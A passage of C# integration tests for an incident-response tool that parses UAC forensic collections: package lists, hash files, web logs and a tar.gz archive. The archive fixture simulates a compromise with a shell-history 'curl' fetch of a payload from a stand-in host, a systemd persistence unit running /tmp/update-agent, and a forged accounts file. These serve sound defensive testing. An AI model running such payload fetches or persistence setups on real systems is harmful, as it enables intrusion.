                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-28 10:00:00 +0800 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-28 10:00:00 +0800 INF Operating system: linux\r\n" +
                    "2026-07-28 10:00:00 +0800 INF Hostname: UAC-PACKAGES-01\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(packages, "dpkg_-l.txt"),
                    "Desired=Unknown/Install/Remove/Purge/Hold\r\n" +
                    "||/ Name Version Architecture Description\r\n" +
                    "+++-==================-==================-============-================\r\n" +
                    "ii  openssh-server 1:9.2p1-2+deb12u5 amd64 " +
                    new string('d', 3000) + "\r\n" +
                    "rc  telnet 0.17-41 amd64 legacy client\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(packages,
                    "rpm_-q_-a_--queryformat_installtime_name_version_release.txt"),
                    "1722140000~bash~5.2.26-3.el9\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(packages, "dnf_list_installed.txt"),
                    "Installed Packages\r\n" +
                    "Warning: repository metadata is stale\r\n" +
                    "audit.x86_64 3.1.5-1.el9 @System\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(packages, "pacman_-Q_-m.txt"),
                    "custom-agent 1.2.3-1\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(packages, "apk_info_-vv.txt"),
                    "busybox-1.36.1-r2 - Size optimized toolbox\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(packages, "flatpak_list.txt"),
                    "Name\tApplication ID\tVersion\tBranch\tInstallation\r\n" +
                    "Calculator\torg.gnome.Calculator\t46.0\tstable\tsystem\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(packages, "snap_list.txt"),
                    "Name Version Rev Tracking Publisher Notes\r\n" +
                    "core22 20240111 1122 latest/stable canonical** base\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(packages,
                    "brew_list_--versions_--multiple.txt"),
                    "wget 1.21.4 1.21.3\r\n",
                    new UTF8Encoding(false));

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                if (c == null || c.UacEvidence == null || !c.UacEvidence.IsUac)
                    throw new InvalidOperationException("UAC package evidence was not detected.");

                string csvPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacPackagesCsv);
                if (!File.Exists(csvPath))
                    throw new InvalidOperationException("UAC package canonical CSV was not created.");
                List<Dictionary<string, string>> rows =
                    CorrelationCsvHelper.ReadCsv(csvPath);
                if (rows.Count != 10)
                    throw new InvalidOperationException("Unexpected UAC package row count: " +
                        rows.Count.ToString(CultureInfo.InvariantCulture));

                Dictionary<string, string> dpkg = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Name"),
                        "openssh-server", StringComparison.Ordinal));
                if (dpkg == null ||
                    !string.Equals(CorrelationCsvHelper.Get(dpkg, "State"),
                        "installed", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(dpkg, "Architecture"),
                        "amd64", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(dpkg, "ObservedAtUtc"),
                        "2026-07-28T02:00:00.0000000Z", StringComparison.Ordinal) ||
                    CorrelationCsvHelper.Get(dpkg, "Description").Length != 2048 ||
                    CorrelationCsvHelper.Get(dpkg, "Details").IndexOf(
                        "canonical_field_truncated=true", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("dpkg package fields were not normalized.");

                Dictionary<string, string> removed = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Name"),
                        "telnet", StringComparison.Ordinal));
                if (removed == null ||
                    !string.Equals(CorrelationCsvHelper.Get(removed, "State"),
                        "removed-config-remains", StringComparison.Ordinal))
                    throw new InvalidOperationException("dpkg non-installed state was collapsed into installed.");

                Dictionary<string, string> rpm = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Manager"),
                        "rpm", StringComparison.Ordinal));
                if (rpm == null ||
                    !string.Equals(CorrelationCsvHelper.Get(rpm, "InstallTimeUtc"),
                        "2024-07-28T04:13:20.0000000Z", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(rpm, "InstallTimeParseStatus"),
                        "epoch-parsed", StringComparison.Ordinal))
                    throw new InvalidOperationException("RPM install epoch was not preserved.");

                Dictionary<string, string> dnf = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Manager"),
                        "dnf", StringComparison.Ordinal));
                if (dnf == null ||
                    !string.Equals(CorrelationCsvHelper.Get(dnf, "Name"),
                        "audit", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(dnf, "Architecture"),
                        "x86_64", StringComparison.Ordinal))
                    throw new InvalidOperationException("DNF name/architecture was not normalized.");

                Dictionary<string, string> flatpak = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Manager"),
                        "flatpak", StringComparison.Ordinal));
                if (flatpak == null ||
                    !string.Equals(CorrelationCsvHelper.Get(flatpak, "Name"),
                        "org.gnome.Calculator", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(flatpak, "Scope"),
                        "system", StringComparison.Ordinal))
                    throw new InvalidOperationException("Flatpak application identity was not normalized.");

                if (rows.Count(x => string.Equals(
                    CorrelationCsvHelper.Get(x, "Manager"), "brew",
                    StringComparison.Ordinal)) != 2)
                    throw new InvalidOperationException("Multiple Homebrew versions were not preserved.");

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c,
                    ArtifactNames.UacEvidenceIndexCsv));
                string dpkgEvidence = evidenceIndex.Split(new string[] {
                    "\r\n", "\n" }, StringSplitOptions.RemoveEmptyEntries)
                    .FirstOrDefault(x => x.IndexOf("dpkg_-l.txt",
                        StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(dpkgEvidence) ||
                    dpkgEvidence.IndexOf("\"normalized-source\"",
                        StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Package sources were not indexed as normalized.");

                FactStore store = FactStore.BuildFromCase(c);
                List<Fact> packageFacts = store.Facts.Where(x =>
                    x.Source == UacPackageNormalizer.SourceName).ToList();
                if (packageFacts.Count != 10)
                    throw new InvalidOperationException("Unexpected UAC package fact count.");

                Fact rpmFact = packageFacts.FirstOrDefault(x =>
                    HasEntity(x, "ProductName", "bash") &&
                    HasEntity(x, "ProductVersion", "5.2.26-3.el9") &&
                    HasEntity(x, "PackageManager", "rpm"));
                if (rpmFact == null ||
                    rpmFact.Action != "PackageInstallTimeRecorded" ||
                    rpmFact.TimeKind != FactTimeMetadata.MetadataTimeKind ||
                    rpmFact.Time.Year != 2024)
                    throw new InvalidOperationException("RPM package fact time semantics were not preserved.");

                Fact observedFact = packageFacts.FirstOrDefault(x =>
                    HasEntity(x, "ProductName", "openssh-server"));
                if (observedFact == null ||
                    observedFact.Action != "PackageStateObserved" ||
                    observedFact.TimeKind != FactTimeMetadata.ObservedTimeKind ||
                    observedFact.TimeConfidence != FactTimeMetadata.LowConfidence ||
                    observedFact.ParserNote.IndexOf("does not imply maliciousness",
                        StringComparison.OrdinalIgnoreCase) < 0)
                    throw new InvalidOperationException("Package state observation semantics were not preserved.");

                string untimedPackages = Path.Combine(untimedDir,
                    "live_response", "packages");
                Directory.CreateDirectory(untimedPackages);
                File.WriteAllText(Path.Combine(untimedDir, "uac.log"),
                    "2026-07-28 10:00:00 INF Unix-like Artifacts Collector\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(untimedPackages, "pacman_-Q_-n.txt"),
                    "bash 5.2.037-1\r\n", new UTF8Encoding(false));
                CaseData untimedCase = CaseManager.LoadCaseFromFolder(untimedDir);
                Fact untimedFact = FactStore.BuildFromCase(untimedCase).Facts.FirstOrDefault(x =>
                    x.Source == UacPackageNormalizer.SourceName);
                if (untimedFact == null || untimedFact.Time != DateTime.MinValue ||
                    !untimedFact.FallbackUsed)
                    throw new InvalidOperationException("Offset-less UAC time was invented for package state.");
                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("UAC package integration test failed: " +
                    (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteDir(dir);
                TryDeleteDir(untimedDir);
            }
        }

        private static bool AnalyzeFolder_uac_file_hashes_normalize_multi_platform_formats()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_hashes_" +
                Guid.NewGuid().ToString("N"));
            try
            {
                string executableDir = Path.Combine(dir, "hash_executables");
                string processDir = Path.Combine(dir, "live_response", "process");
                Directory.CreateDirectory(executableDir);
                Directory.CreateDirectory(processDir);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-29 10:00:00 +0800 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-29 10:00:00 +0800 INF Operating system: linux\r\n" +
                    "2026-07-29 10:00:00 +0800 INF Hostname: UAC-HASH-01\r\n",
                    new UTF8Encoding(false));

                string sha256A = new string('A', 64);
                string sha256B = new string('b', 64);
                string sha256C = new string('c', 64);
                string sha256D = new string('2', 64);
                string md5A = new string('d', 32);
                string md5B = new string('e', 32);
                string sha1A = new string('f', 40);
                string executableHashes = Path.Combine(executableDir,
                    "hash_executables.sha256");
                File.WriteAllText(executableHashes,
                    sha256A + "  /usr/bin/bash\r\n" +
                    "SHA256 (/Applications/Evil Tool) = " + sha256B + "\r\n" +
                    "\\" + sha256C + "  /opt/weird\\\\name\\nscript\r\n" +
                    sha256D + "  *leading-star-name\r\n" +
                    new string('1', 40) + "  /wrong-algorithm\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(processDir,
                    "hash_running_processes.md5"),
                    md5A + " */usr/sbin/sshd\r\n" +
                    "MD5 (/opt/agent with spaces) = " + md5B + "\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(processDir,
                    "hash_running_processes.sha1"),
                    "SHA1(/bin/zsh)= " + sha1A + "\r\n",
                    new UTF8Encoding(false));

                string before = EvidenceManifest.ComputeSha256(executableHashes);
                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                if (c == null || c.UacEvidence == null ||
                    !c.UacEvidence.IsUac)
                    throw new InvalidOperationException(
                        "UAC hash evidence was not detected.");

                string csvPath = CaseManager.ResolveArtifactPath(c,
                    ArtifactNames.UacFileHashesCsv);
                if (string.IsNullOrEmpty(csvPath) || !File.Exists(csvPath))
                    throw new InvalidOperationException(
                        "UAC file-hash canonical CSV was not created.");
                if (File.Exists(Path.Combine(dir,
                    ArtifactNames.UacFileHashesCsv)))
                    throw new InvalidOperationException(
                        "Canonical UAC file hashes were written into the evidence root.");
                if (!string.Equals(before,
                    EvidenceManifest.ComputeSha256(executableHashes),
                    StringComparison.OrdinalIgnoreCase))
                    throw new InvalidOperationException(
                        "UAC hash source changed during analysis.");

                List<Dictionary<string, string>> rows =
                    CorrelationCsvHelper.ReadCsv(csvPath);
                if (rows.Count != 7)
                    throw new InvalidOperationException(
                        "Unexpected UAC file-hash row count: " +
                        rows.Count.ToString(CultureInfo.InvariantCulture));

                Dictionary<string, string> bash = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Path"),
                        "/usr/bin/bash", StringComparison.Ordinal));
                if (bash == null ||
                    !string.Equals(CorrelationCsvHelper.Get(bash, "Hash"),
                        sha256A.ToLowerInvariant(), StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(bash, "SourceKind"),
                        "executable-inventory", StringComparison.Ordinal))
                    throw new InvalidOperationException(
                        "GNU checksum output was not normalized.");

                Dictionary<string, string> bsd = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Path"),
                        "/Applications/Evil Tool", StringComparison.Ordinal));
                if (bsd == null ||
                    !string.Equals(CorrelationCsvHelper.Get(bsd, "InputFormat"),
                        "named-digest", StringComparison.Ordinal))
                    throw new InvalidOperationException(
                        "BSD/OpenSSL digest output was not normalized.");

                Dictionary<string, string> escaped = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "Hash"),
                        sha256C, StringComparison.Ordinal));
                if (escaped == null ||
                    CorrelationCsvHelper.Get(escaped, "Path").IndexOf(
                        "\\n", StringComparison.Ordinal) < 0 ||
                    CorrelationCsvHelper.Get(escaped, "Path").IndexOf(
                        "\\\\", StringComparison.Ordinal) >= 0)
                    throw new InvalidOperationException(
                        "Escaped checksum path did not remain single-row safe.");
                if (!rows.Any(x => string.Equals(
                    CorrelationCsvHelper.Get(x, "Hash"), sha256D,
                    StringComparison.Ordinal) && string.Equals(
                    CorrelationCsvHelper.Get(x, "Path"),
                    "*leading-star-name", StringComparison.Ordinal)))
                    throw new InvalidOperationException(
                        "A leading star in a text-mode file name was lost.");

                string evidenceIndexPath = CaseManager.ResolveArtifactPath(c,
                    ArtifactNames.UacEvidenceIndexCsv);
                List<Dictionary<string, string>> evidenceRows =
                    CorrelationCsvHelper.ReadCsv(evidenceIndexPath);
                List<Dictionary<string, string>> hashSources = evidenceRows
                    .Where(x => string.Equals(
                        CorrelationCsvHelper.Get(x, "Category"), "FileHash",
                        StringComparison.Ordinal))
                    .ToList();
                if (hashSources.Count != 3 || hashSources.Any(x =>
                    !string.Equals(CorrelationCsvHelper.Get(x,
                        "AnalysisStatus"), "normalized-source",
                        StringComparison.Ordinal)))
                    throw new InvalidOperationException(
                        "UAC hash sources were not indexed as normalized.");

                FactStore store = FactStore.BuildFromCase(c);
                List<Fact> facts = store.Facts.Where(x =>
                    x.Source == UacFileHashNormalizer.SourceName).ToList();
                if (facts.Count != 7)
                    throw new InvalidOperationException(
                        "Unexpected UAC file-hash fact count.");
                Fact sshd = facts.FirstOrDefault(x =>
                    HasEntity(x, "Hash", md5A) &&
                    HasEntity(x, "Path", "/usr/sbin/sshd") &&
                    HasEntity(x, "HashAlgorithm", "md5"));
                if (sshd == null || sshd.Time != DateTime.MinValue ||
                    sshd.TimeKind != FactTimeMetadata.UnknownTimeKind ||
                    !sshd.FallbackUsed ||
                    sshd.CollectionStep != "Execution Artifacts" ||
                    sshd.CollectionStatus != "imported" ||
                    sshd.ParseLevel != FactProvenanceMetadata.StructuredParseLevel ||
                    sshd.ParserNote.IndexOf("does not imply maliciousness",
                        StringComparison.OrdinalIgnoreCase) < 0)
                    throw new InvalidOperationException(
                        "UAC file-hash fact semantics were not preserved.");
                if (!c.LoadWarnings.Any(x => x.IndexOf(
                    "unsupported, mismatched, or oversized line",
                    StringComparison.OrdinalIgnoreCase) >= 0))
                    throw new InvalidOperationException(
                        "Malformed UAC hash lines were not surfaced.");
                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException(
                    "UAC file-hash integration test failed: " +
                    (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeFolder_uac_web_logs_parse_access_error_gzip_and_time_semantics()
        {
            string dir = Path.Combine(Path.GetTempPath(), "ircol_uac_web_" +
                Guid.NewGuid().ToString("N"));
            try
            {
                string apache = Path.Combine(dir, "[root]", "var", "log",
                    "apache2");
                string nginx = Path.Combine(dir, "[root]", "var", "log",
                    "nginx");
                Directory.CreateDirectory(apache);
                Directory.CreateDirectory(nginx);
                File.WriteAllText(Path.Combine(dir, "uac.log"),
                    "2026-07-28 10:00:00 +0800 INF Unix-like Artifacts Collector\r\n" +
                    "2026-07-28 10:00:00 +0800 INF Operating system: linux\r\n" +
                    "2026-07-28 10:00:00 +0800 INF Hostname: UAC-WEB-01\r\n",
                    new UTF8Encoding(false));

                File.WriteAllText(Path.Combine(apache, "access.log"),
                    "203.0.113.10 - alice [28/Jul/2026:10:15:30 +0800] \"POST /upload?x=1 HTTP/1.1\" 201 512 \"https://ref.example/\" \"curl/8.0\"\r\n" +
                    "example.test:443 2001:db8::10 - bob [28/Jul/2026:02:16:00 +0000] \"GET /admin HTTP/2.0\" 403 123 \"-\" \"Mozilla/5.0\"\r\n" +
                    "192.0.2.1 - - [28/Jul/2026:02:16:30 +0000] \"GET /long HTTP/1.1\" 200 4 \"-\" \"" +
                    new string('u', 5000) + "\"\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(apache, "error.log"),
                    "[Mon Jul 28 10:16:01.123456 2026] [core:error] [pid 4321:tid 99] [client 203.0.113.11:54321] AH00124: Request exceeded limit\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(apache, "access.log.bad"),
                    "custom-json-format-without-supported-envelope\r\n",
                    new UTF8Encoding(false));

                using (var compressedFile = new FileStream(
                    Path.Combine(nginx, "access.log.1.gz"), FileMode.Create,
                    FileAccess.Write, FileShare.None))
                using (var compressed = new GZipStream(compressedFile,
                    CompressionMode.Compress))
                using (var writer = new StreamWriter(compressed,
                    new UTF8Encoding(false)))
                {
                    writer.WriteLine("198.51.100.5 - - [28/Jul/2026:02:17:00 +0000] \"GET /health HTTP/1.1\" 200 2 \"-\" \"monitor/1.0\"");
                }
                File.WriteAllText(Path.Combine(nginx, "error.log"),
                    "2026/07/28 10:17:01 [error] 123#123: *1 connect() failed (111: Connection refused) while connecting to upstream, client: 198.51.100.6, server: api.example, request: \"GET /api HTTP/1.1\", upstream: \"http://127.0.0.1:8080/api\", host: \"api.example\"\r\n",
                    new UTF8Encoding(false));

                CaseData c = CaseManager.LoadCaseFromFolder(dir);
                if (c == null || c.UacEvidence == null || !c.UacEvidence.IsUac)
                    throw new InvalidOperationException("UAC web evidence was not detected.");

                string csvPath = CaseManager.ResolveArtifactPath(c,
                    ArtifactNames.UacWebServerEventsCsv);
                if (!File.Exists(csvPath))
                    throw new InvalidOperationException("UAC web canonical CSV was not created.");
                List<Dictionary<string, string>> rows =
                    CorrelationCsvHelper.ReadCsv(csvPath);
                if (rows.Count != 6)
                    throw new InvalidOperationException("Unexpected UAC web row count: " +
                        rows.Count.ToString(CultureInfo.InvariantCulture));

                Dictionary<string, string> access = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "RequestTarget"),
                        "/upload?x=1", StringComparison.Ordinal));
                if (access == null ||
                    !string.Equals(CorrelationCsvHelper.Get(access, "TimeUtc"),
                        "2026-07-28T02:15:30.0000000Z", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(access, "RemoteAddress"),
                        "203.0.113.10", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(access, "Method"),
                        "POST", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(access, "StatusCode"),
                        "201", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(access, "User"),
                        "alice", StringComparison.Ordinal))
                    throw new InvalidOperationException("Apache combined access fields were not normalized.");

                Dictionary<string, string> vhost = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "VirtualHost"),
                        "example.test:443", StringComparison.Ordinal));
                if (vhost == null ||
                    !string.Equals(CorrelationCsvHelper.Get(vhost, "RemoteAddress"),
                        "2001:db8::10", StringComparison.Ordinal) ||
                    !string.IsNullOrEmpty(CorrelationCsvHelper.Get(vhost,
                        "RemotePort")))
                    throw new InvalidOperationException("Vhost/IPv6 access fields were not preserved.");

                Dictionary<string, string> longAgent = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "RequestTarget"),
                        "/long", StringComparison.Ordinal));
                if (longAgent == null ||
                    CorrelationCsvHelper.Get(longAgent, "UserAgent").Length != 4096 ||
                    CorrelationCsvHelper.Get(longAgent, "Details").IndexOf(
                        "canonical_field_truncated=true", StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Long web headers were not bounded with provenance.");

                Dictionary<string, string> apacheError = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "ProcessId"),
                        "4321", StringComparison.Ordinal));
                if (apacheError == null ||
                    !string.IsNullOrEmpty(CorrelationCsvHelper.Get(apacheError,
                        "TimeUtc")) ||
                    !string.Equals(CorrelationCsvHelper.Get(apacheError,
                        "TimeParseStatus"), "local-time-no-offset",
                        StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(apacheError,
                        "RemoteAddress"), "203.0.113.11",
                        StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(apacheError,
                        "RemotePort"), "54321", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(apacheError,
                        "Severity"), "error", StringComparison.Ordinal))
                    throw new InvalidOperationException("Apache error fields/time boundary were not preserved.");

                Dictionary<string, string> nginxError = rows.FirstOrDefault(x =>
                    string.Equals(CorrelationCsvHelper.Get(x, "ProcessId"),
                        "123", StringComparison.Ordinal));
                if (nginxError == null ||
                    !string.Equals(CorrelationCsvHelper.Get(nginxError,
                        "ServerType"), "nginx", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(nginxError,
                        "RemoteAddress"), "198.51.100.6",
                        StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(nginxError,
                        "VirtualHost"), "api.example", StringComparison.Ordinal) ||
                    !string.Equals(CorrelationCsvHelper.Get(nginxError,
                        "RequestTarget"), "/api", StringComparison.Ordinal) ||
                    !string.IsNullOrEmpty(CorrelationCsvHelper.Get(nginxError,
                        "TimeUtc")))
                    throw new InvalidOperationException("Nginx error context was not normalized.");

                string evidenceIndex = File.ReadAllText(CaseManager.ResolveArtifactPath(c,
                    ArtifactNames.UacEvidenceIndexCsv));
                string[] evidenceRows = evidenceIndex.Split(new string[] {
                    "\r\n", "\n" }, StringSplitOptions.RemoveEmptyEntries);
                string gzipEvidence = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("access.log.1.gz",
                        StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(gzipEvidence) ||
                    gzipEvidence.IndexOf("\"normalized-source\"",
                        StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Gzip web log was not indexed as normalized.");
                string invalidEvidence = evidenceRows.FirstOrDefault(x =>
                    x.IndexOf("access.log.bad",
                        StringComparison.OrdinalIgnoreCase) >= 0);
                if (string.IsNullOrEmpty(invalidEvidence) ||
                    invalidEvidence.IndexOf("\"indexed-raw\"",
                        StringComparison.Ordinal) < 0)
                    throw new InvalidOperationException("Unsupported web format was not retained as indexed-raw.");

                FactStore store = FactStore.BuildFromCase(c);
                List<Fact> webFacts = store.Facts.Where(x =>
                    x.Source == UacWebServerEventNormalizer.SourceName).ToList();
                if (webFacts.Count != 6)
                    throw new InvalidOperationException("Unexpected UAC web fact count.");
                Fact accessFact = webFacts.FirstOrDefault(x =>
                    HasEntity(x, "RemoteIP", "203.0.113.10") &&
                    HasEntity(x, "HttpMethod", "POST") &&
                    HasEntity(x, "RequestTarget", "/upload?x=1") &&
                    HasEntity(x, "HttpStatus", "201"));
                if (accessFact == null ||
                    accessFact.Action != "HttpRequestObserved" ||
                    accessFact.TimeKind != FactTimeMetadata.EventTimeKind ||
                    accessFact.ParserNote.IndexOf("proxy",
                        StringComparison.OrdinalIgnoreCase) < 0)
                    throw new InvalidOperationException("Web access fact entities were not emitted.");

                Fact errorFact = webFacts.FirstOrDefault(x =>
                    x.Action == "WebServerErrorMessageObserved" &&
                    HasEntity(x, "ProcessId", "123"));
                if (errorFact == null || errorFact.Time != DateTime.MinValue ||
                    !errorFact.FallbackUsed)
                    throw new InvalidOperationException("Offset-less web error invented timeline time.");
                return true;
            }
            catch (Exception ex)
            {
                throw new InvalidOperationException("UAC web integration test failed: " +
                    (ex.Message ?? ""), ex);
            }
            finally
            {
                TryDeleteDir(dir);
            }
        }

        private static bool AnalyzeArchive_uac_tar_gz_ingests_complete_evidence()
        {
            string work = Path.Combine(Path.GetTempPath(), "ircol_uac_archive_" + Guid.NewGuid().ToString("N"));
            string source = Path.Combine(work, "source");
            string archive = Path.Combine(work, "uac-complete.tar.gz");
            string extractedCache = null;
            try
            {
                string top = Path.Combine(source, "uac-complete");
                Directory.CreateDirectory(Path.Combine(top, "live_response", "process"));
                Directory.CreateDirectory(Path.Combine(top, "live_response", "network"));
                Directory.CreateDirectory(Path.Combine(top, "live_response", "packages"));
                Directory.CreateDirectory(Path.Combine(top, "[root]", "var", "log"));
                Directory.CreateDirectory(Path.Combine(top, "[root]", "var", "log", "nginx"));
                Directory.CreateDirectory(Path.Combine(top, "[root]", "var", "lib", "example"));
                Directory.CreateDirectory(Path.Combine(top, "[root]", "etc", "systemd", "system"));
                Directory.CreateDirectory(Path.Combine(top, "[root]", "home", "alice"));

                File.WriteAllText(Path.Combine(top, "uac.log"),
                    "2026-07-27 01:00:00 +0800 INF UAC version: 3.2.0\r\n" +
                    "2026-07-27 01:00:00 +0800 INF Operating system: linux\r\n" +
                    "2026-07-27 01:00:00 +0800 INF System architecture: x86_64\r\n" +
                    "2026-07-27 01:00:00 +0800 INF Hostname: UAC-ARCHIVE-01\r\n" +
                    "2026-07-27 01:00:00 +0800 INF Profile: ir_triage\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "live_response", "process", "ps_-eo_pid_user_etime_args.txt"),
                    "2026-07-27 01:00:00\r\nPID USER ELAPSED COMMAND\r\n1 root 01:00 /sbin/init\r\n4242 alice 00:05 /usr/bin/curl https://example.test\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "live_response", "network", "ss_-tulpen.txt"),
                    "2026-07-27 01:00:00\r\nNetid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\r\n" +
                    "tcp ESTAB 0 0 10.0.0.5:4444 203.0.113.77:443 users:((\"curl\",pid=4242,fd=5))\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "live_response", "packages", "dpkg_-l.txt"),
                    "||/ Name Version Architecture Description\r\n" +
                    "ii  curl 8.10.1-1 amd64 command line transfer tool\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "[root]", "var", "log", "auth.log"),
                    "Jul 27 00:59:00 uac-host sshd[777]: Accepted publickey for alice from 203.0.113.77 port 55222 ssh2\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "[root]", "var", "log", "nginx", "access.log"),
                    "203.0.113.77 - alice [27/Jul/2026:00:59:30 +0800] \"GET /payload HTTP/1.1\" 200 42 \"-\" \"curl/8.10.1\"\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "[root]", "etc", "passwd"),
                    "root:x:0:0:root:/root:/bin/bash\r\nalice:x:1000:1000:Alice:/home/alice:/bin/bash\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "[root]", "etc", "group"),
                    "root:x:0:\r\nalice:x:1000:alice\r\nsudo:x:27:alice\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "[root]", "etc", "shadow"),
                    "root:!:20000:0:99999:7:::\r\nalice:$6$redacted-hash:20000:0:99999:7:::\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "[root]", "home", "alice", ".bash_history"),
                    "#1785085200\r\ncurl https://example.test/payload\r\nwhoami\r\n",
                    new UTF8Encoding(false));
                File.WriteAllText(Path.Combine(top, "[root]", "etc", "systemd", "system", "update-agent.service"),
                    "[Service]\nExecStart=/tmp/update-agent\n",
                    new UTF8Encoding(false));
                File.WriteAllBytes(Path.Combine(top, "[root]", "var", "lib", "example", "state.db"),
                    new byte[] { 0x00, 0x01, 0x02, 0x03 });
                File.WriteAllText(Path.Combine(top, ArtifactNames.UacAccountsCsv),
                    "RecordType,Name,Id,PrimaryGroupId,Home,Shell,Members,PasswordState,Description,SourcePath\r\n" +
                    "User,forged-archive-user,0,0,/root,/bin/sh,,set,forged,forged.csv\r\n",
                    new UTF8Encoding(false));

                Directory.CreateDirectory(work);
                WriteTarGzFromFolder(source, archive);

                CaseData c = CaseManager.LoadCaseFromPath(archive);
                if (c == null) return false;
                extractedCache = c.CachePath;
                if (!string.Equals(c.SourceFormat, "tar.gz", StringComparison.Ordinal)) return false;
                if (string.IsNullOrWhiteSpace(c.SourceEvidenceSha256) || c.SourceEvidenceSha256.Length != 64) return false;
                if (c.UacEvidence == null || !c.UacEvidence.IsUac) return false;
                if (!string.Equals(c.UacEvidence.Version, "3.2.0", StringComparison.Ordinal)) return false;
                if (c.UacEvidence.RawOnlyCount < 1 || c.UacEvidence.ParserEligibleCount < 3)
                    throw new InvalidOperationException("Unexpected UAC intake coverage counters: raw=" + c.UacEvidence.RawOnlyCount + ", eligible=" + c.UacEvidence.ParserEligibleCount + ".");
                if (!string.Equals(c.Hostname, "UAC-ARCHIVE-01", StringComparison.Ordinal)) return false;
                if (c.EvidenceFiles == null || c.EvidenceFiles.Count < 9) return false;
                string evidenceIndexPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacEvidenceIndexCsv);
                string accountsPath = CaseManager.ResolveArtifactPath(c, ArtifactNames.UacAccountsCsv);
                if (!File.Exists(evidenceIndexPath)) return false;
                if (!File.Exists(accountsPath)) return false;
                if (!File.Exists(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacShellHistoryCsv))) return false;
                if (!File.Exists(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacPersistenceCsv))) return false;
                if (!File.Exists(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacPackagesCsv))) return false;
                if (!File.Exists(CaseManager.ResolveArtifactPath(c, ArtifactNames.UacWebServerEventsCsv))) return false;
                string accountsCsv = File.ReadAllText(accountsPath);
